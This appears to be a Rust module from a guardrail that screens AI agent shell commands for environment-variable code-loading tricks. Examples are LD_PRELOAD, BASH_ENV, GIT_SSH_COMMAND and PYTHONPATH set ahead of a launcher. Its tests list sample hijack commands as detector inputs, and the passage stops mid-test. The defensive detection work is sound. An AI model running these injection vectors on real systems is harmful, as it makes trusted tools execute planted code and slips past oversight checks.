//! `env_code_loading_critical` and `env_code_loading` (R3-1 / Round-4 census):
//! pair leading, `env`-wrapper, and `export`ed environment assignments with
//! the program they launch.
//!
//! Critical code-loading variables (`LD_PRELOAD`, `LD_AUDIT`, `BASH_ENV`,
//! `ENV`, `PROMPT_COMMAND`, `GIT_SSH_COMMAND`, `GIT_EXEC_PATH`, `LESSOPEN`,
//! `OPENSSL_CONF`) run on the Block tier (`env_code_loading_critical`) so they
//! never depend on probabilistic judge allows; the remaining Round-4 vectors
//! run on the Judge tier (`env_code_loading`).

use crate::command_facts::syntax::{
    Budget, FactsCommand, FactsList, FactsSimple, FactsWord, parse_tolerant,
};
use crate::command_facts::{Dialect, heuristic_input};
use crate::types::ToolCall;

/// Block-tier row name for critical env-var code-loading vectors.
pub(crate) const ENV_CODE_LOADING_CRITICAL: &str = "env_code_loading_critical";

/// Judge-tier row name for launcher-paired env-var / config-hook vectors.
pub(crate) const ENV_CODE_LOADING: &str = "env_code_loading";

const SHELL_LAUNCHERS: &[&str] = &["bash", "sh", "zsh", "dash", "ksh"];
const BUILD_LAUNCHERS: &[&str] = &[
    "make", "gmake", "cmake", "ninja", "cargo", "go", "pip", "pip3", "npm",
];
const EDITOR_LAUNCHERS: &[&str] = &[
    "git",
    "crontab",
    "visudo",
    "sudo",
    "sudoedit",
    "systemctl",
    "kubectl",
    "helm",
    "gh",
    "vi",
    "vim",
    "nvim",
    "less",
];
const PAGER_LAUNCHERS: &[&str] = &[
    "git",
    "man",
    "psql",
    "mysql",
    "sqlite3",
    "systemctl",
    "journalctl",
    "aws",
    "az",
    "gcloud",
    "docker",
    "gh",
];
const BROWSER_LAUNCHERS: &[&str] = &[
    "xdg-open", "open", "python", "python3", "gh", "git", "npm", "cargo", "go",
];
const CONFIG_HOME_LAUNCHERS: &[&str] = &[
    "git", "curl", "wget", "ssh", "gpg", "openssl", "cargo", "go", "npm", "node", "python",
    "python3", "ruby", "perl", "bash", "sh", "zsh", "dash", "ksh", "nvim", "vim", "gh", "aws",
    "kubectl", "docker", "helm", "man", "less", "xdg-open",
];
const TMPDIR_LAUNCHERS: &[&str] = &[
    "mktemp", "sort", "gcc", "cc", "clang", "rustc", "cargo", "go", "make", "python", "python3",
    "node", "ruby", "perl", "git", "tar", "zip", "unzip", "cpio", "sqlite3", "openssl", "curl",
    "wget",
];

/// Match a critical Block-tier env-var code-loading vector paired with its launcher.
pub(super) fn env_code_loading_critical(tc: &ToolCall) -> bool {
    matches_env_code_loading(tc, true)
}

/// Match a non-critical Judge-tier env-var code-loading vector paired with its launcher.
pub(super) fn env_code_loading(tc: &ToolCall) -> bool {
    matches_env_code_loading(tc, false)
}

#[derive(Clone, Default)]
struct EnvState {
    exported: Vec<(String, String)>,
    assigned: Vec<(String, String)>,
    allexport: bool,
}

impl EnvState {
    fn set_var(list: &mut Vec<(String, String)>, name: String, value: String) {
        list.retain(|(k, _)| k != &name);
        list.push((name, value));
    }

    fn existing_value(&self, name: &str) -> String {
        self.assigned
            .iter()
            .find(|(k, _)| k == name)
            .map(|(_, v)| v.clone())
            .unwrap_or_default()
    }

    fn assign(&mut self, name: String, value: String) {
        let already_exported = self.exported.iter().any(|(k, _)| *k == name);
        Self::set_var(&mut self.assigned, name.clone(), value.clone());
        if self.allexport || already_exported {
            Self::set_var(&mut self.exported, name, value);
        }
    }

    fn assign_append(&mut self, name: String, suffix: String) {
        let mut combined = self.existing_value(&name);
        combined.push_str(&suffix);
        self.assign(name, combined);
    }

    fn export_value(&mut self, name: String, value: String) {
        Self::set_var(&mut self.assigned, name.clone(), value.clone());
        Self::set_var(&mut self.exported, name, value);
    }

    fn export_append_value(&mut self, name: String, suffix: String) {
        let mut combined = self.existing_value(&name);
        combined.push_str(&suffix);
        self.export_value(name, combined);
    }

    fn export_existing(&mut self, name: &str) {
        if let Some((_, val)) = self.assigned.iter().find(|(k, _)| k == name).cloned() {
            Self::set_var(&mut self.exported, name.to_string(), val);
        }
    }

    fn unexport(&mut self, name: &str) {
        self.exported.retain(|(k, _)| k != name);
    }

    fn unset(&mut self, name: &str) {
        self.exported.retain(|(k, _)| k != name);
        self.assigned.retain(|(k, _)| k != name);
    }
}

fn matches_env_code_loading(tc: &ToolCall, critical_only: bool) -> bool {
    let Some((Dialect::PosixShell, text)) = heuristic_input(tc) else {
        return false;
    };
    let mut budget = Budget::for_input(text.len());
    let parsed = parse_tolerant(&text, &mut budget);
    let mut state = EnvState::default();
    if scan_list(&parsed.list, critical_only, &mut state) {
        return true;
    }
    // R17-E1: bash `${var@P}` prompt expansion evaluates command substitutions
    // embedded in the referenced variable's value.
    !critical_only && has_bash_prompt_transform(&parsed.list)
}

fn has_bash_prompt_transform(list: &FactsList) -> bool {
    fn word_has_prompt_transform(raw: &str) -> bool {
        let bytes = raw.as_bytes();
        let mut i = 0;
        let mut in_single = false;
        while i < bytes.len() {
            let b = bytes[i];
            if b == b'\\' && !in_single && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == b'\'' {
                in_single = !in_single;
                i += 1;
                continue;
            }
            if !in_single && b == b'$' && bytes.get(i + 1) == Some(&b'{') {
                let mut j = i + 2;
                while j < bytes.len() && (bytes[j].is_ascii_alphanumeric() || bytes[j] == b'_') {
                    j += 1;
                }
                if j > i + 2
                    && bytes.get(j) == Some(&b'@')
                    && bytes.get(j + 1) == Some(&b'P')
                    && bytes.get(j + 2) == Some(&b'}')
                {
                    return true;
                }
            }
            i += 1;
        }
        false
    }
    for pipeline in &list.pipelines {
        for cmd in &pipeline.commands {
            match cmd {
                FactsCommand::Simple(simple) => {
                    if simple
                        .program
                        .iter()
                        .chain(&simple.args)
                        .any(|w| word_has_prompt_transform(&w.raw))
                        || simple
                            .assignments
                            .iter()
                            .any(|a| word_has_prompt_transform(&a.value.raw))
                    {
                        return true;
                    }
                }
                FactsCommand::Compound(compound) => {
                    if compound
                        .words
                        .iter()
                        .any(|w| word_has_prompt_transform(&w.raw))
                        || compound
                            .assignments
                            .iter()
                            .any(|a| word_has_prompt_transform(&a.value.raw))
                        || compound.bodies.iter().any(has_bash_prompt_transform)
                    {
                        return true;
                    }
                }
            }
        }
    }
    false
}

fn normalize_prog(raw: &str) -> String {
    let base = raw.rsplit('/').next().unwrap_or(raw).to_ascii_lowercase();
    base.strip_suffix(".exe").unwrap_or(&base).to_string()
}

fn is_python_launcher(prog: &str) -> bool {
    prog == "python"
        || prog == "python2"
        || prog == "python3"
        || prog == "pypy"
        || prog == "pypy3"
        || (prog.starts_with("python3.")
            && prog[8..].bytes().all(|b| b.is_ascii_digit() || b == b'.'))
}

fn is_shell_var(name: &str) -> bool {
    matches!(
        name,
        "BASH_ENV" | "ENV" | "PROMPT_COMMAND" | "INPUTRC" | "SHELLOPTS" | "PS4" | "CDPATH"
    ) || name.starts_with("BASH_FUNC_")
}

fn assignment_matches(name: &str, value: &str, prog: &str, critical_only: bool) -> bool {
    if value.is_empty() {
        return false;
    }
    if critical_only {
        return match name {
            "LD_PRELOAD" | "LD_AUDIT" => !prog.is_empty() && prog != "env",
            "BASH_ENV" | "ENV" | "PROMPT_COMMAND" => SHELL_LAUNCHERS.contains(&prog),
            "GIT_SSH_COMMAND" | "GIT_EXEC_PATH" => prog == "git",
            "LESSOPEN" => prog == "less",
            "OPENSSL_CONF" => prog == "openssl",
            _ => false,
        };
    }
    match name {
        "LD_LIBRARY_PATH" | "DYLD_INSERT_LIBRARIES" | "DYLD_LIBRARY_PATH" => {
            !prog.is_empty() && prog != "env"
        }
        "INPUTRC" | "SHELLOPTS" | "PS4" => SHELL_LAUNCHERS.contains(&prog),
        n if n.starts_with("BASH_FUNC_") => SHELL_LAUNCHERS.contains(&prog),
        "PYTHONSTARTUP" | "PYTHONPATH" | "PYTHONHOME" | "PYTHONUSERBASE" => {
            is_python_launcher(prog)
        }
        "NODE_OPTIONS" | "NODE_PATH" => matches!(prog, "node" | "nodejs" | "deno" | "bun"),
        "RUBYOPT" | "RUBYLIB" => matches!(prog, "ruby" | "irb"),
        "PERL5OPT" | "PERL5LIB" => prog == "perl",
        "GIT_TEMPLATE_DIR" | "GIT_ASKPASS" | "SSH_ASKPASS" | "GIT_CONFIG_COUNT" => prog == "git",
        n if n.starts_with("GIT_CONFIG_KEY_") || n.starts_with("GIT_CONFIG_VALUE_") => {
            prog == "git"
        }
        "EDITOR" | "VISUAL" => EDITOR_LAUNCHERS.contains(&prog),
        "PAGER" => value != "cat" && PAGER_LAUNCHERS.contains(&prog),
        "MANPAGER" => value != "cat" && prog == "man",
        "LESSCLOSE" => prog == "less",
        "BROWSER" => BROWSER_LAUNCHERS.contains(&prog),
        "CDPATH" => prog == "cd",
        "CC" | "CXX" | "MAKEFLAGS" => BUILD_LAUNCHERS.contains(&prog),
        "RUSTC_WRAPPER" | "CARGO_BUILD_RUSTC" | "CARGO_BUILD_RUSTC_WRAPPER" => {
            matches!(prog, "cargo" | "rustc")
        }
        "GOFLAGS" => prog == "go",
        "MAVEN_OPTS" => matches!(prog, "mvn" | "mvnw"),
        "GRADLE_OPTS" => matches!(prog, "gradle" | "gradlew"),
        "DOTNET_STARTUP_HOOKS" | "CORECLR_PROFILER" => prog == "dotnet",
        "NPM_CONFIG_SCRIPT_SHELL" => matches!(prog, "npm" | "npx" | "pnpm" | "yarn"),
        "PIP_INDEX_URL" => matches!(prog, "pip" | "pip3") || is_python_launcher(prog),
        "UV_INDEX_URL" => prog == "uv",
        "COMPOSER_HOME" => prog == "composer",
        "GEM_HOME" => matches!(prog, "gem" | "bundle" | "bundler" | "ruby"),
        "LD_DEBUG_OUTPUT" => !prog.is_empty() && prog != "env",
        "LOCPATH" | "HOSTALIASES" | "RESOLV_HOST_CONF" | "SSLKEYLOGFILE" => {
            !prog.is_empty() && prog != "env"
        }
        "P4CONFIG" => prog == "p4",
        "GOPATH" | "GOBIN" => prog == "go",
        "CURL_HOME" => prog == "curl",
        "WGETRC" => prog == "wget",
        "XDG_CONFIG_HOME" | "HOME" => CONFIG_HOME_LAUNCHERS.contains(&prog),
        "TMPDIR" => {
            !matches!(value.trim_end_matches('/'), "/tmp" | "/var/tmp")
                && TMPDIR_LAUNCHERS.contains(&prog)
        }
        _ => false,
    }
}

fn scan_list(list: &FactsList, critical_only: bool, state: &mut EnvState) -> bool {
    for pipeline in &list.pipelines {
        for command in &pipeline.commands {
            match command {
                FactsCommand::Simple(simple) => {
                    if scan_simple(simple, critical_only, state) {
                        return true;
                    }
                }
                FactsCommand::Compound(compound) => {
                    for assignment in &compound.assignments {
                        if scan_word_expansions(&assignment.value, critical_only, state) {
                            return true;
                        }
                    }
                    for word in &compound.words {
                        if scan_word_expansions(word, critical_only, state) {
                            return true;
                        }
                    }
                    for body in &compound.bodies {
                        let mut sub_state = state.clone();
                        if scan_list(body, critical_only, &mut sub_state) {
                            return true;
                        }
                    }
                }
            }
        }
    }
    false
}

fn scan_word_expansions(word: &FactsWord, critical_only: bool, state: &EnvState) -> bool {
    word.expansions.iter().any(|expansion| {
        let mut sub_state = state.clone();
        scan_list(&expansion.body, critical_only, &mut sub_state)
    })
}

/// Split an `env -S` payload on ASCII whitespace respecting single and double
/// quotes (without rejecting `$`, so `env -S 'BASH_ENV=/tmp/x bash -c "echo $HOME"'`
/// is still decomposed for launcher matching).
fn split_env_s_payload(payload: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut current: Option<String> = None;
    let mut chars = payload.chars();
    while let Some(ch) = chars.next() {
        match ch {
            ch if ch.is_ascii_whitespace() => {
                if let Some(word) = current.take() {
                    out.push(word);
                }
            }
            '#' if current.is_none() => break,
            '\'' => {
                let text = current.get_or_insert_with(String::new);
                for next in chars.by_ref() {
                    if next == '\'' {
                        break;
                    }
                    text.push(next);
                }
            }
            '"' => {
                let text = current.get_or_insert_with(String::new);
                while let Some(next) = chars.next() {
                    if next == '"' {
                        break;
                    }
                    if next == '\\'
                        && let Some(escaped) = chars.next()
                    {
                        text.push(if escaped == '_' { ' ' } else { escaped });
                        continue;
                    }
                    text.push(next);
                }
            }
            '\\' => {
                if let Some(escaped) = chars.next() {
                    if escaped == '_' {
                        if let Some(word) = current.take() {
                            out.push(word);
                        }
                    } else {
                        current.get_or_insert_with(String::new).push(escaped);
                    }
                }
            }
            ch => current.get_or_insert_with(String::new).push(ch),
        }
    }
    if let Some(word) = current {
        out.push(word);
    }
    out
}

const MAX_ENV_SPLIT_PASSES: usize = 16;

fn unwrap_env_tokens(args: &[String]) -> (Vec<(String, String)>, Option<String>, Vec<String>) {
    let mut tokens: Vec<String> = args.to_vec();
    let mut assigns = Vec::new();
    let mut i = 0;
    let mut after_sep = false;
    let mut splits = 0usize;
    while i < tokens.len() {
        let val = tokens[i].clone();
        if !after_sep {
            if val == "--" {
                after_sep = true;
                i += 1;
                continue;
            }
            if matches!(
                val.as_str(),
                "-u" | "--unset" | "-C" | "--chdir" | "-a" | "--argv0"
            ) {
                i += 2;
                continue;
            }
            if matches!(val.as_str(), "-S" | "--split-string") {
                if splits < MAX_ENV_SPLIT_PASSES
                    && let Some(payload) = tokens.get(i + 1).cloned()
                {
                    splits += 1;
                    let spliced = split_env_s_payload(&payload);
                    tokens.splice(i..i + 2, spliced);
                    continue;
                }
                i += 2;
                continue;
            }
            if let Some(payload) = val.strip_prefix("--split-string=") {
                if splits < MAX_ENV_SPLIT_PASSES {
                    splits += 1;
                    let spliced = split_env_s_payload(payload);
                    tokens.splice(i..=i, spliced);
                    continue;
                }
                i += 1;
                continue;
            }
            if val.starts_with('-') && !val.starts_with("--") && val.len() > 1 {
                if let Some((pos, _)) = val[1..].char_indices().find(|&(_, ch)| ch == 'S') {
                    let after = 1 + pos + 1;
                    if splits < MAX_ENV_SPLIT_PASSES {
                        if after < val.len() {
                            splits += 1;
                            let spliced = split_env_s_payload(&val[after..]);
                            tokens.splice(i..=i, spliced);
                            continue;
                        } else if let Some(payload) = tokens.get(i + 1).cloned() {
                            splits += 1;
                            let spliced = split_env_s_payload(&payload);
                            tokens.splice(i..i + 2, spliced);
                            continue;
                        }
                    }
                }
                let bytes = val.as_bytes();
                if matches!(bytes.last(), Some(b'a' | b'u' | b'C'))
                    && bytes[1..bytes.len() - 1]
                        .iter()
                        .all(|b| matches!(b, b'i' | b'0' | b'v'))
                {
                    i += 2;
                    continue;
                }
                i += 1;
                continue;
            }
            if val.starts_with('-') && val != "-" {
                i += 1;
                continue;
            }
        }
        if let Some((raw_name, value)) = val.split_once('=') {
            let name = raw_name.strip_suffix('+').unwrap_or(raw_name);
            if !name.is_empty() && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') {
                assigns.push((name.to_string(), value.to_string()));
                i += 1;
                continue;
            }
        }
        let rest = tokens.split_off(i + 1);
        return (assigns, Some(normalize_prog(&val)), rest);
    }
    (assigns, None, Vec::new())
}

enum LaunchUnwrap {
    /// Unwrapped a launch wrapper into `(inner_program, inner_args, is_external_wrapper)`.
    Inner(String, Vec<String>, bool),
    /// Wrapper only performs an in-shell lookup without executing a binary (`command -v`/`-V`).
    NoExec,
    /// Program is not a launch wrapper.
    NotWrapper,
}

fn valid_env_var_name(name: &str) -> bool {
    let mut chars = name.chars();
    matches!(chars.next(), Some('_' | 'a'..='z' | 'A'..='Z'))
        && chars.all(|ch| matches!(ch, '_' | 'a'..='z' | 'A'..='Z' | '0'..='9'))
}

/// Recognize a bash/zsh `NAME+=VALUE` (or trailing `NAME=VALUE` after a `+=`
/// prefix word) assignment word that strict POSIX `syntax.rs` leaves in
/// `program`/`args` (`H50-09`).
fn parse_prefix_assignment_word(word: &FactsWord) -> Option<(String, bool, String)> {
    let raw_equals = word.raw.find('=')?;
    let raw_lhs = word.raw[..raw_equals].replace("\\\n", "");
    let is_append = raw_lhs.ends_with('+');
    let name = raw_lhs.strip_suffix('+').unwrap_or(&raw_lhs);
    if !valid_env_var_name(name) {
        return None;
    }
    let value = word
        .value
        .get(raw_lhs.len()..)?
        .strip_prefix('=')?
        .to_string();
    Some((name.to_string(), is_append, value))
}

/// Unwrap one launch wrapper (`setsid`, `nice`, `nohup`, `command`, `stdbuf`,
/// `timeout`, `exec`, `time`, `ionice`, `builtin`, `unbuffer`) into its inner
/// `(program, args)`.
fn unwrap_launch_wrapper(prog: &str, args: &[String]) -> LaunchUnwrap {
    let mut i = 0;
    let mut after_sep = false;
    let is_external = match prog {
        "command" => {
            while i < args.len() {
                let w = args[i].as_str();
                if !after_sep && w == "--" {
                    after_sep = true;
                    i += 1;
                    continue;
                }
                if !after_sep && w.starts_with('-') && w != "-" {
                    if !w.starts_with("--") && (w.contains('v') || w.contains('V')) {
                        // `command -v` / `-V` only queries PATH without executing.
                        return LaunchUnwrap::NoExec;
                    }
                    i += 1;
                    continue;
                }
                break;
            }
            false
        }
        "builtin" => {
            while i < args.len() {
                let w = args[i].as_str();
                if !after_sep && w == "--" {
                    after_sep = true;
                    i += 1;
                    continue;
                }
                if !after_sep && w.starts_with('-') && w != "-" {
                    i += 1;
                    continue;
                }
                break;
            }
            false
        }
        "nohup" | "setsid" | "unbuffer" => {
            while i < args.len() {
                let w = args[i].as_str();
                if !after_sep && w == "--" {
                    after_sep = true;
                    i += 1;
                    continue;
                }
                if !after_sep && w.starts_with('-') && w != "-" {
                    i += 1;
                    continue;
                }
                break;
            }
            true
        }
        "time" => {
            while i < args.len() {
                let w = args[i].as_str();
                if !after_sep && w == "--" {
                    after_sep = true;
                    i += 1;
                    continue;
                }
                if !after_sep && matches!(w, "-o" | "-f" | "--output" | "--format") {
                    i += 2;
                    continue;
                }
                if !after_sep && w.starts_with('-') && w != "-" {
                    i += 1;
                    continue;
                }
                break;
            }
            true
        }
        "exec" => {
            while i < args.len() {
                let w = args[i].as_str();
                if !after_sep && w == "--" {
                    after_sep = true;
                    i += 1;
                    continue;
                }
                if !after_sep && w == "-a" {
                    i += 2;
                    continue;
                }
                if !after_sep && w.starts_with('-') && w != "-" {
                    i += 1;
                    continue;
                }
                break;
            }
            false
        }
        "nice" => {
            while i < args.len() {
                let w = args[i].as_str();
                if !after_sep && w == "--" {
                    after_sep = true;
                    i += 1;
                    continue;
                }
                if !after_sep && matches!(w, "-n" | "--adjustment") {
                    i += 2;
                    continue;
                }
                if !after_sep && w.starts_with('-') && w != "-" {
                    i += 1;
                    continue;
                }
                break;
            }
            true
        }
        "stdbuf" => {
            while i < args.len() {
                let w = args[i].as_str();
                if !after_sep && w == "--" {
                    after_sep = true;
                    i += 1;
                    continue;
                }
                if !after_sep
                    && matches!(w, "-i" | "-o" | "-e" | "--input" | "--output" | "--error")
                {
                    i += 2;
                    continue;
                }
                if !after_sep && w.starts_with('-') && w != "-" {
                    i += 1;
                    continue;
                }
                break;
            }
            true
        }
        "ionice" => {
            while i < args.len() {
                let w = args[i].as_str();
                if !after_sep && w == "--" {
                    after_sep = true;
                    i += 1;
                    continue;
                }
                if !after_sep && matches!(w, "-c" | "-n" | "-p" | "-P" | "-u") {
                    i += 2;
                    continue;
                }
                if !after_sep && w.starts_with('-') && w != "-" {
                    i += 1;
                    continue;
                }
                break;
            }
            true
        }
        "timeout" => {
            while i < args.len() {
                let w = args[i].as_str();
                if !after_sep && w == "--" {
                    after_sep = true;
                    i += 1;
                    continue;
                }
                if !after_sep && matches!(w, "-k" | "-s" | "--kill-after" | "--signal") {
                    i += 2;
                    continue;
                }
                if !after_sep && w.starts_with('-') && w != "-" {
                    i += 1;
                    continue;
                }
                break;
            }
            // Skip mandatory duration operand before inner command.
            i += 1;
            true
        }
        _ => return LaunchUnwrap::NotWrapper,
    };
    let Some(next) = args.get(i) else {
        return if prog == "command" {
            LaunchUnwrap::NoExec
        } else {
            LaunchUnwrap::NotWrapper
        };
    };
    LaunchUnwrap::Inner(normalize_prog(next), args[i + 1..].to_vec(), is_external)
}

fn scan_simple(simple: &FactsSimple, critical_only: bool, state: &mut EnvState) -> bool {
    for assignment in &simple.assignments {
        if scan_word_expansions(&assignment.value, critical_only, state) {
            return true;
        }
    }
    if let Some(program) = &simple.program
        && scan_word_expansions(program, critical_only, state)
    {
        return true;
    }
    for arg in &simple.args {
        if scan_word_expansions(arg, critical_only, state) {
            return true;
        }
    }

    let mut prefix_assigns: Vec<(String, bool, String)> = simple
        .assignments
        .iter()
        .filter(|a| !a.array)
        .map(|a| (a.name.clone(), false, a.value.value.clone()))
        .collect();

    let mut words: Vec<&FactsWord> = Vec::with_capacity(simple.args.len() + 1);
    if let Some(program_word) = &simple.program {
        words.push(program_word);
    }
    words.extend(simple.args.iter());

    let mut cmd_idx = 0usize;
    while let Some(word) = words.get(cmd_idx) {
        let Some((name, is_append, value)) = parse_prefix_assignment_word(word) else {
            break;
        };
        if cmd_idx == 0 && !is_append {
            break;
        }
        prefix_assigns.push((name, is_append, value));
        cmd_idx += 1;
    }

    // Standalone assignments (no program word): record variable values so
    // subsequent `export VAR` / `declare -x VAR` / `set -a` statements (H13-02)
    // and shell-scoped vars (`PROMPT_COMMAND`, `CDPATH`, `BASH_ENV`, ...) apply.
    let Some(program_word) = words.get(cmd_idx).copied() else {
        for (name, is_append, value) in prefix_assigns {
            if is_append {
                state.assign_append(name, value);
            } else {
                state.assign(name, value);
            }
        }
        return false;
    };

    let mut prog = normalize_prog(&program_word.value);
    let mut prog_args: Vec<String> = words[cmd_idx + 1..]
        .iter()
        .map(|a| a.value.clone())
        .collect();

    // Unwrap leading `builtin` before inspecting shell state builtins (`builtin export ...`).
    if prog == "builtin"
        && let LaunchUnwrap::Inner(inner, rest, _) = unwrap_launch_wrapper("builtin", &prog_args)
    {
        prog = inner;
        prog_args = rest;
    }

    if prog == "set" {
        let mut j = 0;
        while j < prog_args.len() {
            let arg = prog_args[j].as_str();
            if arg == "--" {
                break;
            }
            if arg == "-o" {
                if prog_args.get(j + 1).map(String::as_str) == Some("allexport") {
                    state.allexport = true;
                }
                j += 2;
                continue;
            }
            if arg == "+o" {
                if prog_args.get(j + 1).map(String::as_str) == Some("allexport") {
                    state.allexport = false;
                }
                j += 2;
                continue;
            }
            if arg.starts_with('-') && !arg.starts_with("--") && arg[1..].contains('a') {
                state.allexport = true;
            } else if arg.starts_with('+') && arg[1..].contains('a') {
                state.allexport = false;
            }
            j += 1;
        }
        return false;
    }

    if prog == "export" {
        let mut unexport = false;
        let mut after_sep = false;
        for arg in &prog_args {
            if !after_sep && arg == "--" {
                after_sep = true;
                continue;
            }
            if !after_sep && arg.starts_with('-') {
                if !arg.starts_with("--") && arg[1..].contains('n') {
                    unexport = true;
                }
                continue;
            }
            if let Some((raw_name, val)) = arg.split_once('=') {
                let is_append = raw_name.ends_with('+');
                let name = raw_name.strip_suffix('+').unwrap_or(raw_name);
                if unexport {
                    state.unexport(name);
                } else if is_append {
                    state.export_append_value(name.to_string(), val.to_string());
                } else {
                    state.export_value(name.to_string(), val.to_string());
                }
            } else if unexport {
                state.unexport(arg);
            } else {
                state.export_existing(arg);
            }
        }
        return false;
    }

    if matches!(prog.as_str(), "declare" | "typeset") {
        let mut has_export = false;
        let mut has_unexport = false;
        let mut after_sep = false;
        for arg in &prog_args {
            if !after_sep && arg == "--" {
                after_sep = true;
                continue;
            }
            if !after_sep && arg.starts_with('-') && !arg.starts_with("--") {
                if arg[1..].contains('x') {
                    has_export = true;
                }
                continue;
            }
            if !after_sep && arg.starts_with('+') {
                if arg[1..].contains('x') {
                    has_unexport = true;
                }
                continue;
            }
            if let Some((raw_name, val)) = arg.split_once('=') {
                let is_append = raw_name.ends_with('+');
                let name = raw_name.strip_suffix('+').unwrap_or(raw_name);
                if has_export {
                    if is_append {
                        state.export_append_value(name.to_string(), val.to_string());
                    } else {
                        state.export_value(name.to_string(), val.to_string());
                    }
                } else if has_unexport {
                    if is_append {
                        state.assign_append(name.to_string(), val.to_string());
                    } else {
                        state.assign(name.to_string(), val.to_string());
                    }
                    state.unexport(name);
                } else if is_append {
                    state.assign_append(name.to_string(), val.to_string());
                } else {
                    state.assign(name.to_string(), val.to_string());
                }
            } else if has_export {
                state.export_existing(arg);
            } else if has_unexport {
                state.unexport(arg);
            }
        }
        return false;
    }

    if prog == "unset" {
        for arg in &prog_args {
            if arg.starts_with('-') {
                continue;
            }
            state.unset(arg);
        }
        return false;
    }

    let mut effective: Vec<(String, String)> = Vec::new();
    for (name, is_append, value) in prefix_assigns {
        let combined = if is_append {
            let mut existing = effective
                .iter()
                .rev()
                .find(|(k, _)| k == &name)
                .map(|(_, v)| v.clone())
                .unwrap_or_else(|| state.existing_value(&name));
            existing.push_str(&value);
            existing
        } else {
            value
        };
        effective.push((name, combined));
    }
    effective.extend(state.exported.iter().cloned());
    effective.extend(
        state
            .assigned
            .iter()
            .filter(|(k, _)| is_shell_var(k))
            .cloned(),
    );

    // H13-01 & H13-03: unwrap arbitrarily stacked `env` and launch wrappers
    // (`setsid`, `nice`, `nohup`, `command`, `stdbuf`, `timeout`, `exec`, `time`,
    // `ionice`, `builtin`, `unbuffer`) within a strict hop bound.
    let mut unwrapped_external = false;
    for _ in 0..16 {
        if prog == "env" {
            unwrapped_external = true;
            let (env_assigns, inner_prog, inner_args) = unwrap_env_tokens(&prog_args);
            effective.extend(env_assigns);
            if let Some(inner) = inner_prog {
                prog = inner;
                prog_args = inner_args;
                continue;
            }
            return false;
        }
        match unwrap_launch_wrapper(&prog, &prog_args) {
            LaunchUnwrap::Inner(inner, inner_args, is_external) => {
                unwrapped_external |= is_external;
                prog = inner;
                prog_args = inner_args;
            }
            LaunchUnwrap::NoExec => {
                if !unwrapped_external {
                    return false;
                }
                break;
            }
            LaunchUnwrap::NotWrapper => break,
        }
    }

    effective
        .iter()
        .any(|(name, val)| assignment_matches(name, val, &prog, critical_only))
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn call(cmd: &str) -> ToolCall {
        ToolCall {
            provider: String::new(),
            call_id: String::new(),
            name: "bash".into(),
            arguments: json!({ "command": cmd }),
            index: None,
        }
    }

    #[test]
    fn critical_vectors_match_block_tier() {
        for cmd in [
            "LD_AUDIT=/tmp/mw_r4.so ls",
            "LD_PRELOAD=/tmp/mw_r4.so ls",
            "env LD_AUDIT=/tmp/mw_r4.so ls",
            "BASH_ENV=/tmp/mw_r4.sh bash -c true",
            "ENV=/tmp/mw_r4.sh sh -c true",
            "PROMPT_COMMAND='id' bash -c true",
            "GIT_EXEC_PATH=/tmp/mw_r4 git status",
            "GIT_SSH_COMMAND=/tmp/mw_r4 git ls-remote ssh://example.test/r",
            "LESSOPEN='|/tmp/mw_r4 %s' less /etc/hostname",
            "OPENSSL_CONF=/tmp/mw_r4.cnf openssl version",
        ] {
            assert!(
                env_code_loading_critical(&call(cmd)),
                "critical expected for: {cmd}"
            );
        }
    }

    #[test]
    fn judge_vectors_match_without_false_positives_on_true() {
        for cmd in [
            "LD_LIBRARY_PATH=/tmp/mw_r4 ls",
            "DYLD_INSERT_LIBRARIES=/tmp/mw_r4.dylib ls",
            "PYTHONUSERBASE=/tmp/mw_r4 python3 -c 'pass'",
            "PYTHONHOME=/tmp/mw_r4 python3 -c 'pass'",
            "GIT_TEMPLATE_DIR=/tmp/mw_r4 git init /tmp/r",
            "GIT_ASKPASS=/tmp/mw_r4 git clone http://example.test/r",
            "SSH_ASKPASS=/tmp/mw_r4 DISPLAY=:0 git ls-remote ssh://example.test/r",
            "EDITOR=/tmp/mw_r4 git commit -m x",
            "VISUAL=/tmp/mw_r4 git commit -m x",
            "PAGER=/tmp/mw_r4 git log",
            "MANPAGER=/tmp/mw_r4 man ls",
            "BROWSER=/tmp/mw_r4 xdg-open http://example.test",
            "CDPATH=/tmp/mw_r4 cd sub",
            "TMPDIR=/tmp/mw_r4 mktemp",
            "CURL_HOME=/tmp/mw_r4 curl --version",
            "RUSTC_WRAPPER=/tmp/mw_r4 cargo build",
            "CARGO_BUILD_RUSTC=/tmp/mw_r4 cargo build",
            "GOPATH=/tmp/mw_r4 go build ./...",
            "GOBIN=/tmp/mw_r4 go install ./...",
            "XDG_CONFIG_HOME=/tmp/mw_r4 git config --list",
            "HOME=/tmp/mw_r4 git config --list",
            "WGETRC=/tmp/mw_r4.rc wget --version",
            "INPUTRC=/tmp/mw_r4.inputrc bash -i -c true",
            "PERL5LIB=/tmp/mw_r4 perl -e 'print 1'",
        ] {
            assert!(env_code_loading(&call(cmd)), "judge expected for: {cmd}");
        }
        for benign in [
            "ls -la",
            "git status",
            "PAGER=cat git log",
            "env HOME=/var/tmp/mwmarker-r8/home /usr/bin/true",
            "env TMPDIR=/var/tmp/mwmarker-r8/tmp /usr/bin/true",
            "FOO=bar ls",
            "env -S 'FOO=bar ls'",
        ] {
            assert!(
                !env_code_loading_critical(&call(benign)) && !env_code_loading(&call(benign)),
                "benign flagged: {benign}"
            );
        }
    }

    #[test]
    fn env_split_string_vectors_match() {
        for cmd in [
            r#"env -S 'BASH_ENV=/tmp/mw_r4.sh bash -c "echo hi"'"#,
            r"env -S 'LD_PRELOAD=/tmp/mw_r4.so ls'",
            r#"env -iS 'BASH_ENV=/tmp/mw_r4.sh bash -c "echo $HOME"'"#,
            r"env --split-string='ENV=/tmp/mw_r4.sh sh -c true'",
            r"env -S'LD_AUDIT=/tmp/mw_r4.so ls'",
            r#"env -S 'BASH_ENV=/tmp/mw_r4.sh command bash -c true'"#,
        ] {
            assert!(
                env_code_loading_critical(&call(cmd)),
                "critical expected for: {cmd}"
            );
        }
        assert!(env_code_loading(&call(
            r"env -S 'PYTHONUSERBASE=/tmp/mw_r4 python3 -c pass'"
        )));
    }

    #[test]
    fn wave5_r16_env_loaders_and_r17_prompt_transform() {
        for cmd in [
            "MAVEN_OPTS=-javaagent:/tmp/a.jar mvn test",
            "GRADLE_OPTS=-javaagent:/tmp/a.jar gradle build",
